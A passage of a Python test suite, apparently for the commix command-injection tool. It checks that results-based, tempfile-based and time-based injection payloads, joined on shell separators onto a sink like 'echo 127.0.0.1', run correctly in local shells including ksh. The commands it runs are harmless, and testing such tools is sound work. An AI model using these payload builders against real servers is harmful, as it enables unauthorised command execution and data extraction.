  Pathname expansion is turned off first, in the shell that prints, whatever the separator.
  """
  TAG = "QZWVXK"
  CASES = ("a * b", "x?y", "[ab]", "* ? [ab] *")

  def setUp(self):
    self._state = (settings.TARGET_OS, settings.RESULTS_BASED_EXACT_OUTPUT, settings.RESULTS_BASED_NOGLOB, settings.TAMPER_SCRIPTS.copy())
    settings.TARGET_OS, settings.RESULTS_BASED_EXACT_OUTPUT, settings.RESULTS_BASED_NOGLOB = settings.OS.UNIX, False, True
    for name in settings.TAMPER_SCRIPTS:
      settings.TAMPER_SCRIPTS[name] = False
    self.lab = tempfile.mkdtemp(prefix="commix-glob-")
    for name in ("f1", "f2", "a", "b", "x1y"):
      open(os.path.join(self.lab, name), "w").close()

  def tearDown(self):
    settings.TARGET_OS, settings.RESULTS_BASED_EXACT_OUTPUT, settings.RESULTS_BASED_NOGLOB = self._state[:3]
    settings.TAMPER_SCRIPTS.clear()
    settings.TAMPER_SCRIPTS.update(self._state[3])
    shutil.rmtree(self.lab, ignore_errors=True)

  def _read(self, shell, sink, separator, output):
    from src.core.techniques.results_based import rb_payloads
    payload = rb_payloads.cmd_execution(separator, self.TAG, "printf '" + output + "'")
    line = sink + (";" if separator == "" else "") + payload
    out = subprocess.run([shell, "-c", line], cwd=self.lab, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=10).stdout.decode()
    found = re.search(self.TAG * 2 + "(.*?)" + self.TAG * 2, out, re.S)
    return found.group(1) if found else None

  def test_the_output_comes_back_as_it_is_on_every_separator(self):
    shells = [_ for _ in ("/bin/sh", "/bin/bash", "/bin/dash") if os.path.exists(_)]
    for shell in shells:
      for separator in (";", "&", "&&", "|", "\n"):
        for output in self.CASES:
          with self.subTest(shell=shell, separator=separator, output=output):
            self.assertEqual(output, self._read(shell, "echo 127.0.0.1", separator, output))
      for output in self.CASES:
        with self.subTest(shell=shell, separator="||", output=output):
          self.assertEqual(output, self._read(shell, "false", "||", output))
          self.assertIsNone(self._read(shell, "true", "||", output))

  # With no separator, joining it on would bring a separator family in: the payload is the plain one.
  def test_with_no_separator_nothing_is_joined_on(self):
    from src.core.techniques.results_based import rb_payloads
    payload = rb_payloads.cmd_execution("", self.TAG, "id")
    self.assertNotIn("set -f", payload)
    self.assertEqual({}, dict((_, n) for _, n in separators_in(payload).items() if n))

  def test_without_it_the_output_is_read_as_before(self):
    from src.core.techniques.results_based import rb_payloads
    settings.RESULTS_BASED_NOGLOB = False
    self.assertNotIn("set -f", rb_payloads.cmd_execution(";", self.TAG, "id"))

  # Off for the output only: a wildcard of the command's own is for the shell to expand.
  def test_a_wildcard_of_the_command_is_expanded_on_every_separator(self):
    from src.core.techniques.results_based import rb_payloads
    shells = [_ for _ in ("/bin/sh", "/bin/bash", "/bin/dash", "/bin/ksh") if os.path.exists(_)]
    cases = (("echo f?", "f1 f2"), ("echo [ab]", "a b"), ("echo x*", "x1y"), ("for i in f*; do echo $i; done", "f1 f2"),
             ("printf '%s ' '*' f?", "* f1 f2"))
    for shell in shells:
      for separator, sink in ((";", "echo x"), ("&", "echo x"), ("&&", "echo x"), ("|", "echo x"), ("||", "false"), ("\n", "echo x")):
        for command, expected in cases:
          with self.subTest(shell=shell, separator=separator, command=command):
            out = subprocess.run([shell, "-c", sink + rb_payloads.cmd_execution(separator, self.TAG, command)], cwd=self.lab,
                                 stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=10).stdout.decode()
            found = re.search(self.TAG * 2 + "(.*?)" + self.TAG * 2, out, re.S)
            self.assertEqual(expected, found and found.group(1).strip())

  def test_expansion_comes_back_only_where_the_command_needs_it(self):
    from src.core.techniques.results_based import rb_payloads
    self.assertNotIn("set +f", rb_payloads.cmd_execution(";", self.TAG, "id"))
    self.assertIn("set +f", rb_payloads.cmd_execution(";", self.TAG, "ls *"))
    # That script writes its wildcards in once the payload is built.
    settings.TAMPER_SCRIPTS[settings.WILDCARD_TAMPER] = True
    self.assertIn("set +f", rb_payloads.cmd_execution(";", self.TAG, "id"))
    settings.RESULTS_BASED_NOGLOB = False
    self.assertNotIn("set +f", rb_payloads.cmd_execution(";", self.TAG, "ls *"))

  # Each separator is the only operator family the payload may bring in.
  def test_it_is_joined_on_the_characters_of_the_separator(self):
    from src.core.techniques.results_based import rb_payloads
    for separator, written in ((";", "set +f;ls"), ("\n", "set +f\nls"), ("&", "set +f&&ls"), ("&&", "set +f&&ls"),
                               ("|", "! set +f||ls"), ("||", "! set +f||ls")):
      with self.subTest(separator=separator):
        self.assertIn(written, rb_payloads.cmd_execution(separator, self.TAG, "ls *"))
    self.assertNotIn("set +f", rb_payloads.cmd_execution("", self.TAG, "ls *"))

  # A target that does not answer the payload carrying it is read the way it was read before, for the rest of that target.
  def test_unanswered_it_is_left_out_for_the_rest_of_the_target(self):
    from src.core.controller import execution
    from src.core.techniques.results_based import rb_payloads
    built = []
    def send(cmd):
      payload = rb_payloads.cmd_execution(";", self.TAG, cmd)
      built.append("set -f" in payload)
      return None if "set -f" in payload else self.TAG * 3 + "out" + self.TAG * 3
    printed, settings.print_data_to_stdout = settings.print_data_to_stdout, lambda text: None
    answer = execution._answer_text
    try:
      execution._answer_text = lambda response, technique: None if response is None else "out"
      self.assertEqual("out", execution.read_command_output(send, settings.INJECTION_TECHNIQUE.RESULTS_BASED, "id"))
      self.assertEqual([True, False], built)
      self.assertFalse(settings.RESULTS_BASED_NOGLOB)
    finally:
      execution._answer_text = answer
      settings.print_data_to_stdout = printed

@unittest.skipUnless(os.path.exists("/bin/sh") and shutil.which("od"), "needs /bin/sh and od")
class ATempfileOutputOfRepeatedLinesIsReadAsItsCodes(unittest.TestCase):
  """
  The output is written back as one decimal per byte. 'od' prints a run of identical lines as a
  single '*', which the shell then matched against its files: 64 zeros came back as 16 codes and a
  list of file names. Every line is printed, on every separator and substitution.
  """
  def setUp(self):
    self._state = (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.TAMPER_SCRIPTS.copy())
    settings.TARGET_OS = settings.OS.UNIX
    for name in settings.TAMPER_SCRIPTS:
      settings.TAMPER_SCRIPTS[name] = False
    self.lab = tempfile.mkdtemp(prefix="commix-od-")
    for name in ("f1", "f2", "a"):
      open(os.path.join(self.lab, name), "w").close()
    self.written = os.path.join(self.lab, "o.txt")

  def tearDown(self):
    settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = self._state[:3]
    settings.TAMPER_SCRIPTS.clear()
    settings.TAMPER_SCRIPTS.update(self._state[3])
    shutil.rmtree(self.lab, ignore_errors=True)

  def _codes(self, shell, separator, substitution, cmd, length):
    from src.core.techniques.tempfile_based import tfb_payloads
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = substitution
    if os.path.exists(self.written):
      os.remove(self.written)
    payload = tfb_payloads.cmd_execution(separator, cmd, length, self.written, 0, "GET")
    subprocess.run([shell, "-c", "echo 127.0.0.1" + payload], cwd=self.lab, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=20)
    with open(self.written) as written:
      return written.read().split()

  def test_every_line_of_a_repeated_output_is_read(self):
    shells = [_ for _ in ("/bin/sh", "/bin/bash", "/bin/dash") if os.path.exists(_)]
    shapes = ((";", ("$(", ")")), ("\n", ("$(", ")")), ("&", ("$(", ")")), ("&&", ("$(", ")")), ("|", ("$(", ")")),
              ("&", (settings.BACKTICK_SUBSTITUTION, settings.BACKTICK_SUBSTITUTION)),
              ("&&", (settings.BACKTICK_SUBSTITUTION, settings.BACKTICK_SUBSTITUTION)))
    for shell in shells:
      for separator, substitution in shapes:
        for cmd, codes in (("printf %064d 0", ["48"] * 64), ("printf %032d 0", ["48"] * 32), ("printf abcdef", ["97", "98", "99", "100", "101", "102"])):
          with self.subTest(shell=shell, separator=separator, substitution=substitution[0], cmd=cmd):
            self.assertEqual(codes, self._codes(shell, separator, substitution, cmd, len(codes)))

class AnAlternativeShellPipeDelaysOnKsh(unittest.TestCase):
  """
  Under '--alter-shell' the '|' and '||' payloads compared with a test as the last command of a
  pipeline, which ksh93 answers true whatever it compared: no delay was ever seen there, and the
  target was read as not injectable. The comparison is made inside the delay, as on '&'.
  """
  CASES = (
    ("tb", "decision_alter_interpreter", dict(TAG="QZTAGX", output_length=6), dict(TAG="QZTAGX", output_length=7), None),
    ("tb", "cmd_execution_alter_interpreter", dict(cmd="printf abc", output_length=3), dict(cmd="printf abc", output_length=4), None),
    ("tb", "get_length_alter_interpreter", dict(cmd="printf abc", candidate_length=3), dict(cmd="printf abc", candidate_length=4), None),
    ("tb", "get_char_alter_interpreter", dict(cmd="printf abc", num_of_chars=1, ascii_char=97), dict(cmd="printf abc", num_of_chars=1, ascii_char=98), None),
    ("tb", "fp_result_alter_interpreter", dict(cmd="printf 97", num_of_chars=1, ascii_char=97), dict(cmd="printf 97", num_of_chars=1, ascii_char=98), None),
    ("tfb", "decision_alter_interpreter", dict(TAG="QZTAGX", j=6), dict(TAG="QZTAGX", j=7), None),
    ("tfb", "cmd_execution_alter_interpreter", dict(cmd="printf abc", j=3), dict(cmd="printf abc", j=4), None),
    ("tfb", "get_char_alter_interpreter", dict(num_of_chars=1, ascii_char=97), dict(num_of_chars=1, ascii_char=98), "abc\n"),
    ("tfb", "fp_result_alter_interpreter", dict(num_of_chars=1, ascii_char=9), dict(num_of_chars=1, ascii_char=8), "9\n"),
  )

  def setUp(self):
    self._state = (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX)
    settings.TARGET_OS = settings.OS.UNIX
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
    self.work = tempfile.mkdtemp(prefix="commix-ksh-")

  def tearDown(self):
    settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = self._state
    shutil.rmtree(self.work, ignore_errors=True)

  def _build(self, kind, name, arguments, separator):
    from src.core.techniques.time_based import tb_payloads
    from src.core.techniques.tempfile_based import tfb_payloads
    function = getattr(tb_payloads if kind == "tb" else tfb_payloads, name)
    given = dict(separator=separator, timesec=1, http_request_method="GET", OUTPUT_TEXTFILE=os.path.join(self.work, "out.txt"))
    given.update(arguments)
    return function(**dict((_, given[_]) for _ in inspect.signature(function).parameters if _ in given))

  def test_no_pipe_payload_ends_its_pipeline_with_a_test(self):
    for kind, name, delays, _, _ in self.CASES:
      for separator in ("|", "||"):
        with self.subTest(builder=kind + "." + name, separator=separator):
          payload = self._build(kind, name, delays, separator)
          self.assertTrue(payload.startswith("|$("))
          self.assertNotIn("[ ", payload)

  @unittest.skipUnless(os.path.exists("/bin/ksh"), "needs ksh")
  def test_ksh_waits_exactly_where_the_comparison_holds(self):
    interpreter = os.path.join(self.work, "bin")
    os.mkdir(interpreter)
    os.symlink(sys.executable, os.path.join(interpreter, settings.LINUX_PYTHON_INTERPRETER))
    environment = dict(os.environ, PATH=interpreter + os.pathsep + os.environ.get("PATH", ""))
    def took(payload, seed):
      target = os.path.join(self.work, "out.txt")
      if seed is not None:
        with open(target, "w") as handle:
          handle.write(seed)
      elif os.path.exists(target):
        os.remove(target)
      started = time.time()
      subprocess.run(["/bin/ksh", "-c", "echo 127.0.0.1" + payload], cwd=self.work, env=environment, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=30)
      return time.time() - started
    for kind, name, delays, does_not, seed in self.CASES:
      for separator in ("|", "||"):
        with self.subTest(builder=kind + "." + name, separator=separator):
          self.assertGreaterEqual(took(self._build(kind, name, delays, separator), seed), 0.9)
          self.assertLess(took(self._build(kind, name, does_not, separator), seed), 0.6)
